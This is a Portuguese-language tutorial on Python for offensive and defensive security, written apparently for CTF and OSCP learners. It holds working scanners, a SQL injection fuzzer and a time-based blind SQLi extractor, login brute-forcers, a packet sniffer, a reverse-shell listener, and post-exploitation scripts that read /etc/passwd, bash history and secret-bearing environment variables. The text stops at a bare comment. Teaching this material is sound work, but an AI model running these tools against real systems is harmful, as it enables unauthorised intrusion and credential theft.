# 🐍 Python para Segurança Ofensiva & Defensiva
> Guia educacional de Junior a Avançado — HTB / TryHackMe / OSCP style

---

## 📋 Índice

1. [Fundamentos Essenciais](#1-fundamentos-essenciais)
2. [Sockets & Redes](#2-sockets--redes)
3. [Scanner de Portas](#3-scanner-de-portas)
4. [Banner Grabbing & Fingerprinting](#4-banner-grabbing--fingerprinting)
5. [Web Scraping & Reconhecimento](#5-web-scraping--reconhecimento)
6. [Fuzzing de Parâmetros Web](#6-fuzzing-de-parâmetros-web)
7. [Brute Force & Wordlists](#7-brute-force--wordlists)
8. [Manipulação de Pacotes com Scapy](#8-manipulação-de-pacotes-com-scapy)
9. [Criptografia & Hashing](#9-criptografia--hashing)
10. [Automação de Exploits](#10-automação-de-exploits)
11. [Análise de Binários & Arquivos](#11-análise-de-binários--arquivos)
12. [Pós-Exploração & Persistência (Lab)](#12-pós-exploração--persistência-lab)
13. [Ferramentas Clássicas Reimplementadas](#13-ferramentas-clássicas-reimplementadas)
14. [Scripts CTF Essenciais](#14-scripts-ctf-essenciais)
15. [Bibliotecas Indispensáveis](#15-bibliotecas-indispensáveis)

---

> ⚠️ **Uso ético:** Todo conteúdo destina-se a estudo em ambientes controlados (VMs, HTB, THM, laboratórios próprios). Aplicar qualquer técnica em sistemas sem autorização escrita é crime.

---

## 1. Fundamentos Essenciais

### Leitura e manipulação de arquivos

```python
# Ler wordlist linha a linha (eficiente para arquivos grandes)
def load_wordlist(path: str) -> list[str]:
    with open(path, 'r', errors='ignore') as f:
        return [line.strip() for line in f if line.strip()]

wordlist = load_wordlist('/usr/share/wordlists/rockyou.txt')

# Ler arquivo binário (análise de executáveis, imagens, etc.)
with open('arquivo.bin', 'rb') as f:
    data = f.read()
    print(f"Magic bytes: {data[:4].hex()}")

# Escrever resultado de scan
with open('resultados.txt', 'w') as f:
    f.write("IP\tPorta\tServico\n")
    for entry in results:
        f.write(f"{entry['ip']}\t{entry['port']}\t{entry['service']}\n")
```

### Argumentos de linha de comando

```python
import argparse

parser = argparse.ArgumentParser(description='Scanner de portas educacional')
parser.add_argument('-t', '--target',  required=True, help='IP ou hostname alvo')
parser.add_argument('-p', '--ports',   default='1-1024', help='Range de portas (ex: 80,443 ou 1-1024)')
parser.add_argument('-T', '--threads', type=int, default=100, help='Número de threads')
parser.add_argument('-o', '--output',  help='Arquivo de saída')
parser.add_argument('-v', '--verbose', action='store_true', help='Verbose')
args = parser.parse_args()

# Parsear range de portas
def parse_ports(port_str: str) -> list[int]:
    ports = []
    for part in port_str.split(','):
        if '-' in part:
            start, end = part.split('-')
            ports.extend(range(int(start), int(end) + 1))
        else:
            ports.append(int(part))
    return ports
```

### Colorização de output (terminal hacker-style)

```python
class Colors:
    RED    = '\033[91m'
    GREEN  = '\033[92m'
    YELLOW = '\033[93m'
    BLUE   = '\033[94m'
    CYAN   = '\033[96m'
    WHITE  = '\033[97m'
    BOLD   = '\033[1m'
    RESET  = '\033[0m'

def success(msg): print(f"{Colors.GREEN}[+]{Colors.RESET} {msg}")
def error(msg):   print(f"{Colors.RED}[-]{Colors.RESET} {msg}")
def info(msg):    print(f"{Colors.CYAN}[*]{Colors.RESET} {msg}")
def warn(msg):    print(f"{Colors.YELLOW}[!]{Colors.RESET} {msg}")

# Uso
success("Porta 80 aberta — Apache 2.4.49")
error("Conexão recusada em 22")
info("Iniciando scan em 192.168.1.1")
warn("Timeout em 8080, tentando novamente")
```

---

## 2. Sockets & Redes

### Socket TCP básico

```python
import socket

def tcp_connect(host: str, port: int, timeout: float = 3.0) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            return True
    except (socket.timeout, ConnectionRefusedError, OSError):
        return False

# Banner grab via socket
def grab_banner(host: str, port: int, timeout: float = 3.0) -> str | None:
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.sendall(b'\r\n')
            return s.recv(1024).decode('utf-8', errors='ignore').strip()
    except Exception:
        return None

banner = grab_banner('192.168.1.1', 22)
if banner:
    success(f"Banner SSH: {banner}")
```

### Socket UDP

```python
def udp_probe(host: str, port: int, payload: bytes = b'\x00', timeout: float = 2.0) -> bytes | None:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(timeout)
            s.sendto(payload, (host, port))
            data, _ = s.recvfrom(1024)
            return data
    except socket.timeout:
        return None  # Sem resposta (open|filtered)
    except Exception:
        return None

# Probe DNS (UDP 53)
dns_probe = udp_probe('8.8.8.8', 53, b'\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01')
```

### Reverse Shell Listener (para lab próprio)

```python
import socket, threading

def start_listener(host: str = '0.0.0.0', port: int = 4444):
    """Listener simples para receber reverse shells em lab."""
    with socket.socket() as srv:
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((host, port))
        srv.listen(1)
        info(f"Aguardando conexão em {host}:{port}")
        conn, addr = srv.accept()
        success(f"Conexão recebida de {addr}")
        with conn:
            while True:
                cmd = input('shell> ').strip()
                if cmd.lower() in ('exit', 'quit'):
                    break
                conn.sendall((cmd + '\n').encode())
                response = conn.recv(65535).decode(errors='ignore')
                print(response)

# start_listener()
```

---

## 3. Scanner de Portas

### Scanner multi-thread

```python
import socket, threading
from queue import Queue
from datetime import datetime

class PortScanner:
    def __init__(self, target: str, ports: list[int], threads: int = 200, timeout: float = 1.0):
        self.target  = target
        self.ports   = ports
        self.threads = threads
        self.timeout = timeout
        self.open_ports: list[dict] = []
        self.lock = threading.Lock()
        self.queue = Queue()

    def _worker(self):
        while True:
            port = self.queue.get()
            try:
                with socket.create_connection((self.target, port), timeout=self.timeout) as s:
                    # Tenta banner grab
                    try:
                        s.sendall(b'\r\n')
                        banner = s.recv(256).decode(errors='ignore').strip()
                    except Exception:
                        banner = ''
                    with self.lock:
                        self.open_ports.append({'port': port, 'banner': banner})
                        success(f"{port}/tcp  OPEN  {banner[:60]}")
            except Exception:
                pass
            finally:
                self.queue.task_done()

    def scan(self) -> list[dict]:
        info(f"Escaneando {self.target} — {len(self.ports)} portas — {self.threads} threads")
        start = datetime.now()

        for _ in range(min(self.threads, len(self.ports))):
            t = threading.Thread(target=self._worker, daemon=True)
            t.start()

        for port in self.ports:
            self.queue.put(port)

        self.queue.join()
        elapsed = (datetime.now() - start).total_seconds()
        info(f"Scan concluído em {elapsed:.2f}s — {len(self.open_ports)} portas abertas")
        return sorted(self.open_ports, key=lambda x: x['port'])

# Uso
scanner = PortScanner('192.168.1.1', list(range(1, 1025)))
results = scanner.scan()
```

### Detecção de serviço por porta

```python
SERVICE_MAP = {
    21: 'FTP', 22: 'SSH', 23: 'Telnet', 25: 'SMTP',
    53: 'DNS', 80: 'HTTP', 110: 'POP3', 143: 'IMAP',
    443: 'HTTPS', 445: 'SMB', 3306: 'MySQL', 3389: 'RDP',
    5432: 'PostgreSQL', 5900: 'VNC', 6379: 'Redis',
    8080: 'HTTP-Alt', 8443: 'HTTPS-Alt', 27017: 'MongoDB',
}

def guess_service(port: int, banner: str = '') -> str:
    if port in SERVICE_MAP:
        return SERVICE_MAP[port]
    banner_lower = banner.lower()
    if 'ssh' in banner_lower:    return 'SSH'
    if 'ftp' in banner_lower:    return 'FTP'
    if 'smtp' in banner_lower:   return 'SMTP'
    if 'http' in banner_lower:   return 'HTTP'
    return 'Unknown'
```

---

## 4. Banner Grabbing & Fingerprinting

```python
import socket, ssl, re, requests

def http_fingerprint(url: str) -> dict:
    """Coleta headers HTTP para fingerprinting."""
    try:
        r = requests.get(url, timeout=5, allow_redirects=True,
                         headers={'User-Agent': 'Mozilla/5.0'})
        interesting = ['Server', 'X-Powered-By', 'X-AspNet-Version',
                       'X-Generator', 'Via', 'X-Backend-Server']
        found = {h: r.headers[h] for h in interesting if h in r.headers}
        # Detectar framework pelo corpo
        body = r.text[:5000]
        techs = []
        if 'wp-content' in body:          techs.append('WordPress')
        if 'Joomla' in body:              techs.append('Joomla')
        if 'laravel' in body.lower():     techs.append('Laravel')
        if '__django' in body.lower():    techs.append('Django')
        if 'react' in body.lower():       techs.append('React')
        return {
            'status_code': r.status_code,
            'headers': found,
            'technologies': techs,
            'cookies': dict(r.cookies),
            'redirect_chain': [resp.url for resp in r.history],
        }
    except Exception as e:
        return {'error': str(e)}

# Fingerprinting SSL/TLS
def ssl_info(host: str, port: int = 443) -> dict:
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with ctx.wrap_socket(socket.socket(), server_hostname=host) as s:
        s.connect((host, port))
        cert = s.getpeercert()
        return {
            'version': s.version(),
            'cipher': s.cipher(),
            'subject': dict(x[0] for x in cert.get('subject', [])),
            'issuer': dict(x[0] for x in cert.get('issuer', [])),
            'san': [v for t, v in cert.get('subjectAltName', []) if t == 'DNS'],
            'expires': cert.get('notAfter'),
        }
```

---

## 5. Web Scraping & Reconhecimento

### Enumeração de subdomínios

```python
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

def enum_subdomains(domain: str, wordlist: list[str], threads: int = 50) -> list[str]:
    found = []

    def check(sub: str) -> str | None:
        url = f"http://{sub}.{domain}"
        try:
            r = requests.get(url, timeout=3, allow_redirects=False)
            if r.status_code < 500:
                return f"{sub}.{domain} [{r.status_code}]"
        except Exception:
            return None

    with ThreadPoolExecutor(max_workers=threads) as ex:
        futures = {ex.submit(check, sub): sub for sub in wordlist}
        for future in as_completed(futures):
            result = future.result()
            if result:
                found.append(result)
                success(result)

    return found

# Uso com wordlist
subs = ['www', 'mail', 'ftp', 'admin', 'api', 'dev', 'staging', 'test', 'portal']
enum_subdomains('exemplo.com', subs)
```

### Enumeração de diretórios (Gobuster-like)

```python
def dir_enum(base_url: str, wordlist: list[str],
             extensions: list[str] = ['', '.php', '.html', '.txt', '.bak'],
             threads: int = 50, status_filter: list[int] = [200, 301, 302, 403]) -> list[dict]:
    results = []
    paths = []
    for word in wordlist:
        for ext in extensions:
            paths.append(f"{word}{ext}")

    def check(path: str) -> dict | None:
        url = f"{base_url.rstrip('/')}/{path}"
        try:
            r = requests.get(url, timeout=4, allow_redirects=False,
                             headers={'User-Agent': 'Mozilla/5.0'})
            if r.status_code in status_filter:
                return {'url': url, 'status': r.status_code, 'size': len(r.content)}
        except Exception:
            return None

    with ThreadPoolExecutor(max_workers=threads) as ex:
        futures = {ex.submit(check, p): p for p in paths}
        for future in as_completed(futures):
            result = future.result()
            if result:
                results.append(result)
                color = Colors.GREEN if result['status'] == 200 else Colors.YELLOW
                print(f"{color}[{result['status']}]{Colors.RESET} {result['url']} ({result['size']} bytes)")

    return results
```

### Extração de links e emails

```python
from bs4 import BeautifulSoup
import re, requests

def extract_info(url: str) -> dict:
    r = requests.get(url, timeout=5)
    soup = BeautifulSoup(r.text, 'html.parser')

    links = set()
    for tag in soup.find_all('a', href=True):
        links.add(tag['href'])

    emails = set(re.findall(r'[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}', r.text))

    forms = []
    for form in soup.find_all('form'):
        forms.append({
            'action': form.get('action'),
            'method': form.get('method', 'GET').upper(),
            'inputs': [{'name': i.get('name'), 'type': i.get('type', 'text')}
                       for i in form.find_all('input')],
        })

    comments = re.findall(r'<!--(.*?)-->', r.text, re.DOTALL)

    return {
        'links': list(links),
        'emails': list(emails),
        'forms': forms,
        'comments': [c.strip() for c in comments if c.strip()],
    }
```

---

## 6. Fuzzing de Parâmetros Web

### Fuzzer de parâmetros GET/POST

```python
import requests
from typing import Callable

def fuzz_parameter(url: str, param: str, wordlist: list[str],
                   method: str = 'GET',
                   detect_fn: Callable | None = None) -> list[dict]:
    """
    Faz fuzzing de um parâmetro web com uma wordlist.
    detect_fn: função que recebe a resposta e retorna True se interessante.
    """
    results = []
    baseline = requests.get(url, timeout=5)
    baseline_len = len(baseline.content)

    for payload in wordlist:
        try:
            if method.upper() == 'GET':
                r = requests.get(url, params={param: payload}, timeout=5,
                                 allow_redirects=False)
            else:
                r = requests.post(url, data={param: payload}, timeout=5,
                                  allow_redirects=False)

            is_interesting = False
            reason = ''

            if detect_fn:
                is_interesting = detect_fn(r)
                reason = 'custom_detect'
            elif r.status_code != baseline.status_code:
                is_interesting = True
                reason = f'status_diff {baseline.status_code}→{r.status_code}'
            elif abs(len(r.content) - baseline_len) > 100:
                is_interesting = True
                reason = f'size_diff {baseline_len}→{len(r.content)}'

            if is_interesting:
                results.append({'payload': payload, 'status': r.status_code,
                                'size': len(r.content), 'reason': reason})
                success(f"Payload interessante: {repr(payload)} | {reason}")

        except Exception as e:
            if args.verbose if 'args' in dir() else False:
                error(str(e))

    return results

# Uso: fuzzing SQLi
sqli_payloads = ["'", "''", "' OR '1'='1", "' OR 1=1--", "' UNION SELECT NULL--"]
fuzz_parameter('http://lab.local/search', 'q', sqli_payloads)
```

---

## 7. Brute Force & Wordlists

### Brute force HTTP Basic Auth

```python
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

def brute_http_basic(url: str, username: str, passwords: list[str], threads: int = 20) -> str | None:
    found = [None]

    def try_pass(password: str) -> str | None:
        if found[0]:
            return None
        try:
            r = requests.get(url, auth=(username, password), timeout=5)
            if r.status_code == 200:
                return password
        except Exception:
            pass
        return None

    with ThreadPoolExecutor(max_workers=threads) as ex:
        futures = {ex.submit(try_pass, p): p for p in passwords}
        for future in as_completed(futures):
            result = future.result()
            if result:
                found[0] = result
                success(f"Credencial encontrada: {username}:{result}")
                break

    return found[0]
```

### Brute force de formulário web

```python
def brute_form(url: str, user_field: str, pass_field: str,
               username: str, passwords: list[str],
               fail_string: str = 'Invalid', threads: int = 10) -> str | None:
    """Brute force em formulário web por string de falha."""
    found = [None]

    def try_pass(password: str) -> str | None:
        if found[0]:
            return None
        try:
            r = requests.post(url, data={user_field: username, pass_field: password},
                              timeout=5, allow_redirects=True)
            if fail_string not in r.text:
                return password
        except Exception:
            pass
        return None

    with ThreadPoolExecutor(max_workers=threads) as ex:
        futures = {ex.submit(try_pass, p): p for p in passwords}
        for future in as_completed(futures):
            result = future.result()
            if result:
                found[0] = result
                success(f"Senha encontrada: {username}:{result}")
                break

    return found[0]
```

### Gerador de mutações de senha

```python
def mutate_password(base: str) -> list[str]:
    """Gera variações comuns de uma senha base."""
    mutations = [base]
    leet = {'a': '@', 'e': '3', 'i': '1', 'o': '0', 's': '$'}

    # Capitalização
    mutations += [base.capitalize(), base.upper(), base.lower()]

    # Sufixos comuns
    for suffix in ['123', '!', '2024', '2025', '#', '@123', '123!']:
        mutations.append(base + suffix)
        mutations.append(base.capitalize() + suffix)

    # Leet speak
    leet_ver = base
    for char, sub in leet.items():
        leet_ver = leet_ver.replace(char, sub)
    mutations.append(leet_ver)

    return list(set(mutations))
```

---

## 8. Manipulação de Pacotes com Scapy

```python
from scapy.all import *

# SYN Scan (half-open) — requer root
def syn_scan(target: str, ports: list[int]) -> dict:
    results = {'open': [], 'closed': [], 'filtered': []}
    pkt = IP(dst=target) / TCP(dport=ports, flags='S')
    answered, unanswered = sr(pkt, timeout=2, verbose=0)

    for sent, received in answered:
        if received[TCP].flags == 'SA':   # SYN-ACK
            results['open'].append(sent[TCP].dport)
            # Envia RST para fechar
            send(IP(dst=target)/TCP(dport=sent[TCP].dport, flags='R'), verbose=0)
        elif received[TCP].flags == 'RA': # RST-ACK
            results['closed'].append(sent[TCP].dport)

    for sent in unanswered:
        results['filtered'].append(sent[TCP].dport)

    return results

# ICMP Ping Sweep
def ping_sweep(network: str) -> list[str]:
    """Descobre hosts vivos em uma rede (ex: '192.168.1.0/24')."""
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=network),
        timeout=2, verbose=0
    )
    return [rcv.psrc for _, rcv in ans]

# Packet Sniffer simples
def sniff_http(interface: str = 'eth0', count: int = 100):
    """Captura pacotes HTTP (porta 80) e exibe payload."""
    def process(pkt):
        if pkt.haslayer(TCP) and pkt.haslayer(Raw):
            payload = pkt[Raw].load.decode(errors='ignore')
            if 'HTTP' in payload or 'GET' in payload or 'POST' in payload:
                print(f"\n{'='*50}")
                print(f"Src: {pkt[IP].src}:{pkt[TCP].sport}")
                print(f"Dst: {pkt[IP].dst}:{pkt[TCP].dport}")
                print(payload[:500])

    sniff(iface=interface, filter="tcp port 80",
          prn=process, count=count, store=False)
```

---

## 9. Criptografia & Hashing

### Identificação de hashes

```python
import re

HASH_TYPES = {
    r'^[a-f0-9]{32}$':  ['MD5', 'NTLM'],
    r'^[a-f0-9]{40}$':  ['SHA-1', 'MySQL 4.1+'],
    r'^[a-f0-9]{56}$':  ['SHA-224'],
    r'^[a-f0-9]{64}$':  ['SHA-256'],
    r'^[a-f0-9]{96}$':  ['SHA-384'],
    r'^[a-f0-9]{128}$': ['SHA-512'],
    r'^\$2[ab]?\$\d{2}\$.{53}$':   ['bcrypt'],
    r'^\$6\$.{8}\$.{86}$':          ['SHA-512 crypt (Linux)'],
    r'^\$1\$.{8}\$.{22}$':          ['MD5 crypt'],
    r'^[a-f0-9]{32}:[a-f0-9]{32}$': ['MD5 com salt'],
}

def identify_hash(hash_str: str) -> list[str]:
    candidates = []
    for pattern, types in HASH_TYPES.items():
        if re.match(pattern, hash_str.strip(), re.IGNORECASE):
            candidates.extend(types)
    return candidates if candidates else ['Desconhecido']

# Cracking offline (dicionário)
import hashlib

def crack_md5(target_hash: str, wordlist: list[str]) -> str | None:
    for word in wordlist:
        if hashlib.md5(word.encode()).hexdigest() == target_hash.lower():
            return word
    return None

def crack_sha1(target_hash: str, wordlist: list[str]) -> str | None:
    for word in wordlist:
        if hashlib.sha1(word.encode()).hexdigest() == target_hash.lower():
            return word
    return None

# Geração de hashes para referência
def hash_all(value: str) -> dict:
    import hashlib
    return {
        'md5':    hashlib.md5(value.encode()).hexdigest(),
        'sha1':   hashlib.sha1(value.encode()).hexdigest(),
        'sha256': hashlib.sha256(value.encode()).hexdigest(),
        'sha512': hashlib.sha512(value.encode()).hexdigest(),
        'ntlm':   hashlib.new('md4', value.encode('utf-16-le')).hexdigest(),
    }
```

### Encoding / Decoding

```python
import base64, urllib.parse, binascii

def encode_all(value: str) -> dict:
    b = value.encode()
    return {
        'base64':      base64.b64encode(b).decode(),
        'base64_url':  base64.urlsafe_b64encode(b).decode(),
        'hex':         b.hex(),
        'url':         urllib.parse.quote(value),
        'url_full':    urllib.parse.quote(value, safe=''),
        'html_entity': ''.join(f'&#{ord(c)};' for c in value),
        'binary':      ' '.join(f'{byte:08b}' for byte in b),
        'rot13':       value.translate(str.maketrans(
                           'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz',
                           'NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm')),
    }

def decode_all(value: str) -> dict:
    results = {}
    try: results['base64']  = base64.b64decode(value).decode()
    except: pass
    try: results['hex']     = bytes.fromhex(value).decode()
    except: pass
    try: results['url']     = urllib.parse.unquote(value)
    except: pass
    try: results['rot13']   = value.translate(str.maketrans(
                                  'NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm',
                                  'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz'))
    except: pass
    return results
```

---

## 10. Automação de Exploits

### Template para exploits web

```python
import requests, sys, re

TARGET = sys.argv[1] if len(sys.argv) > 1 else 'http://lab.local'

class Exploit:
    def __init__(self, target: str):
        self.target  = target
        self.session = requests.Session()
        self.session.headers.update({'User-Agent': 'Mozilla/5.0'})

    def check_vulnerable(self) -> bool:
        """Verifica se o alvo é vulnerável antes de explorar."""
        raise NotImplementedError

    def exploit(self) -> str:
        """Executa o exploit e retorna resultado."""
        raise NotImplementedError

    def run(self):
        info(f"Alvo: {self.target}")
        if not self.check_vulnerable():
            error("Alvo não parece vulnerável. Abortando.")
            return
        success("Vulnerabilidade confirmada!")
        result = self.exploit()
        if result:
            success(f"Resultado:\n{result}")

# Exemplo concreto: SQLi Time-based blind (para lab)
class SQLiTimeBlind(Exploit):
    def __init__(self, target: str, param: str, delay: float = 3.0):
        super().__init__(target)
        self.param = param
        self.delay = delay

    def check_vulnerable(self) -> bool:
        import time
        payload = f"' AND SLEEP({self.delay})-- -"
        start = time.time()
        self.session.get(self.target, params={self.param: payload}, timeout=10)
        elapsed = time.time() - start
        return elapsed >= self.delay * 0.9

    def extract_char(self, query: str, position: int) -> str:
        """Extrai um caractere por time-based blind."""
        import time
        for char_code in range(32, 127):
            payload = (f"' AND IF(ASCII(SUBSTRING(({query}),{position},1))={char_code},"
                       f"SLEEP({self.delay}),0)-- -")
            start = time.time()
            self.session.get(self.target, params={self.param: payload}, timeout=10)
            if time.time() - start >= self.delay * 0.9:
                return chr(char_code)
        return '?'

    def extract_string(self, query: str, max_len: int = 32) -> str:
        result = ''
        for i in range(1, max_len + 1):
            char = self.extract_char(query, i)
            if char == '?':
                break
            result += char
            print(f"\r[*] Extraindo: {result}", end='', flush=True)
        print()
        return result

    def exploit(self) -> str:
        db_name = self.extract_string("SELECT database()")
        success(f"Banco atual: {db_name}")
        return db_name
```

### Requester com retry e proxy

```python
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

def create_session(proxy: str = None, retries: int = 3) -> requests.Session:
    session = requests.Session()

    # Retry automático
    retry = Retry(total=retries, backoff_factor=0.5,
                  status_forcelist=[500, 502, 503, 504])
    adapter = HTTPAdapter(max_retries=retry)
    session.mount('http://', adapter)
    session.mount('https://', adapter)

    # Proxy (Burp Suite: 127.0.0.1:8080)
    if proxy:
        session.proxies = {'http': proxy, 'https': proxy}
        session.verify = False  # Desabilita SSL para interceptar com Burp

    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
    })
    return session

# Para interceptar no Burp Suite:
# session = create_session(proxy='http://127.0.0.1:8080')
```

---

## 11. Análise de Binários & Arquivos

### Magic bytes e identificação de arquivo

```python
MAGIC_BYTES = {
    b'\x7fELF':         'ELF Binary (Linux)',
    b'MZ':              'PE/EXE (Windows)',
    b'\x89PNG':         'PNG Image',
    b'\xff\xd8\xff':    'JPEG Image',
    b'PK\x03\x04':      'ZIP / JAR / DOCX',
    b'%PDF':            'PDF Document',
    b'\x1f\x8b':        'GZIP',
    b'BZh':             'BZIP2',
    b'\xfd7zXZ':        'XZ',
    b'Rar!':            'RAR Archive',
    b'JFIF':            'JPEG JFIF',
    b'\x00\x00\x01\x00':'ICO',
    b'\xca\xfe\xba\xbe':'Java Class',
    b'rO0A':            'Java Serialized Object (base64)',
}

def identify_file(path: str) -> str:
    with open(path, 'rb') as f:
        header = f.read(16)
    for magic, name in MAGIC_BYTES.items():
        if header.startswith(magic):
            return name
    return 'Unknown / Plain Text'

# Strings de um binário (como o comando `strings`)
def extract_strings(path: str, min_len: int = 4) -> list[str]:
    with open(path, 'rb') as f:
        data = f.read()
    pattern = rb'[\x20-\x7e]{' + str(min_len).encode() + rb',}'
    return [s.decode() for s in re.findall(pattern, data)]

# Buscar padrões em binários
def search_in_binary(path: str, patterns: list[str]) -> dict:
    strings = extract_strings(path)
    results = {}
    for pattern in patterns:
        found = [s for s in strings if re.search(pattern, s, re.IGNORECASE)]
        if found:
            results[pattern] = found
    return results

# Uso: buscar credenciais hardcoded
creds_found = search_in_binary('app.bin', [
    r'password\s*=', r'api_key\s*=', r'secret\s*=',
    r'[a-f0-9]{32}',  # possível MD5/token
])
```

### Esteganografia básica

```python
from PIL import Image

def lsb_extract(image_path: str) -> str:
    """Extrai mensagem oculta via LSB (Least Significant Bit)."""
    img = Image.open(image_path).convert('RGB')
    pixels = list(img.getdata())
    bits = ''
    for r, g, b in pixels:
        bits += str(r & 1) + str(g & 1) + str(b & 1)

    chars = [bits[i:i+8] for i in range(0, len(bits), 8)]
    message = ''
    for char_bits in chars:
        char = chr(int(char_bits, 2))
        if char == '\x00':
            break
        message += char
    return message
```

---

## 12. Pós-Exploração & Persistência (Lab)

> ⚠️ Estas funções destinam-se exclusivamente a **laboratórios próprios e CTFs**. Documentadas para fins educacionais de entender como ataques funcionam e como defendê-los.

### Coleta de informações do sistema

```python
import platform, os, subprocess, getpass

def system_info() -> dict:
    """Coleta informações do sistema comprometido (para estudo em lab)."""
    info = {
        'hostname':  platform.node(),
        'os':        platform.system(),
        'version':   platform.version(),
        'arch':      platform.machine(),
        'user':      getpass.getuser(),
        'cwd':       os.getcwd(),
        'pid':       os.getpid(),
        'env_path':  os.environ.get('PATH', ''),
    }
    # Verifica privilégios
    try:
        info['is_root'] = os.geteuid() == 0  # Unix
    except AttributeError:
        import ctypes
        info['is_admin'] = bool(ctypes.windll.shell32.IsUserAnAdmin())

    return info

# Enumeração de usuários (Unix)
def enum_users_unix() -> list[dict]:
    users = []
    with open('/etc/passwd', 'r') as f:
        for line in f:
            parts = line.strip().split(':')
            if len(parts) >= 7:
                users.append({
                    'username': parts[0], 'uid': parts[2],
                    'gid': parts[3], 'home': parts[5], 'shell': parts[6],
                })
    # Filtra usuários com shell real
    real_shells = ['/bin/bash', '/bin/sh', '/bin/zsh', '/usr/bin/bash']
    return [u for u in users if u['shell'] in real_shells]

# SUID binaries (escalada de privilégio)
def find_suid() -> list[str]:
    """Busca binários SUID — vetor comum de privesc."""
    result = subprocess.run(
        ['find', '/', '-perm', '-4000', '-type', 'f', '2>/dev/null'],
        capture_output=True, text=True, timeout=30
    )
    return result.stdout.strip().split('\n')
```

### Checklist de Privilege Escalation (Linux)

```python
import subprocess, os

def privesc_check() -> dict:
    """
    Automatiza checklist básico de privesc Linux.
    Use apenas em máquinas de lab/CTF.
    """
    checks = {}

    def run(cmd): 
        try:
            return subprocess.check_output(cmd, shell=True, stderr=subprocess.DEVNULL,
                                           timeout=5, text=True).strip()
        except Exception:
            return ''

    checks['user']           = run('id')
    checks['sudo_list']      = run('sudo -l 2>/dev/null')
    checks['writable_paths'] = run('echo $PATH | tr ":" "\n" | xargs -I{} find {} -writable 2>/dev/null')
    checks['cron_jobs']      = run('cat /etc/crontab 2>/dev/null')
    checks['suid_binaries']  = run('find / -perm -4000 -type f 2>/dev/null')
    checks['world_writable'] = run('find / -writable -not -path "*/proc/*" -type f 2>/dev/null | head -20')
    checks['env_vars']       = run('env | grep -i "pass\|secret\|key\|token"')
    checks['history']        = run('cat ~/.bash_history 2>/dev/null | head -20')
    checks['net_connections']= run('ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null')
    checks['docker_group']   = run('id | grep docker')
    checks['lxd_group']      = run('id | grep lxd')

    for check, result in checks.items():
        if result:
            warn(f"[{check}]\n{result}\n")

    return checks
```

---

## 13. Ferramentas Clássicas Reimplementadas

### Netcat em Python

```python
import socket, sys, threading

def nc(host: str, port: int, listen: bool = False):
    """Netcat simples em Python."""
    if listen:
        srv = socket.socket()
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((host, port))
        srv.listen(1)
        info(f"Ouvindo em {host}:{port}")
        conn, addr = srv.accept()
        success(f"Conexão de {addr}")
        s = conn
    else:
        s = socket.socket()
        s.connect((host, port))
        success(f"Conectado a {host}:{port}")

    def recv_thread():
        while True:
            try:
                data = s.recv(4096)
                if not data: break
                sys.stdout.write(data.decode(errors='ignore'))
                sys.stdout.flush()
            except: break

    t = threading.Thread(target=recv_thread, daemon=True)
    t.start()

    try:
        while True:
            line = sys.stdin.readline()
            if not line: break
            s.sendall(line.encode())
    except KeyboardInterrupt:
        pass
    finally:
        s.close()
```

### Whois simples

```python
import socket

def whois(domain: str) -> str:
    with socket.create_connection(('whois.iana.org', 43), timeout=10) as s:
        s.sendall((domain + '\r\n').encode())
        response = b''
        while True:
            chunk = s.recv(4096)
            if not chunk: break
            response += chunk
    return response.decode(errors='ignore')
```

### DNS Lookup completo

```python
import dns.resolver  # pip install dnspython

def dns_enum(domain: str) -> dict:
    record_types = ['A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME', 'SOA', 'PTR']
    results = {}
    for rtype in record_types:
        try:
            answers = dns.resolver.resolve(domain, rtype)
            results[rtype] = [str(r) for r in answers]
        except Exception:
            pass
    return results
```

---

## 14. Scripts CTF Essenciais

### XOR brute force

```python
def xor_bruteforce(ciphertext: bytes, key_len: int = 1) -> list[dict]:
    """Testa todas as chaves XOR de key_len bytes."""
    results = []
    for key_int in range(256 ** key_len):
        key = key_int.to_bytes(key_len, 'big')
        # XOR com key repetida
        plaintext = bytes(b ^ key[i % len(key)] for i, b in enumerate(ciphertext))
        # Scoring: mais caracteres ASCII printáveis = mais provável texto
        score = sum(1 for b in plaintext if 0x20 <= b <= 0x7e)
        results.append({'key': key.hex(), 'score': score,
                        'plaintext': plaintext.decode(errors='replace')})
    return sorted(results, key=lambda x: x['score'], reverse=True)[:10]

# Uso
with open('encrypted.bin', 'rb') as f:
    ct = f.read()
best = xor_bruteforce(ct, key_len=1)
for r in best[:5]:
    print(f"Key: {r['key']} | Score: {r['score']}\n{r['plaintext'][:80]}\n")
```

### Frequency analysis (cifras clássicas)

```python
from collections import Counter

ENGLISH_FREQ = 'etaoinshrdlcumwfgypbvkjxqz'

def frequency_analysis(ciphertext: str) -> str:
    """Análise de frequência para cifras de substituição."""
    letters = [c.lower() for c in ciphertext if c.isalpha()]
    freq = Counter(letters).most_common()
    mapping = {}
    for i, (cipher_char, _) in enumerate(freq):
        if i < len(ENGLISH_FREQ):
            mapping[cipher_char] = ENGLISH_FREQ[i]

    result = ''
    for char in ciphertext:
        if char.lower() in mapping:
            plain = mapping[char.lower()]
            result += plain.upper() if char.isupper() else plain
        else:
            result += char
    return result

# Vigenère brute force (key length detection via IOC)
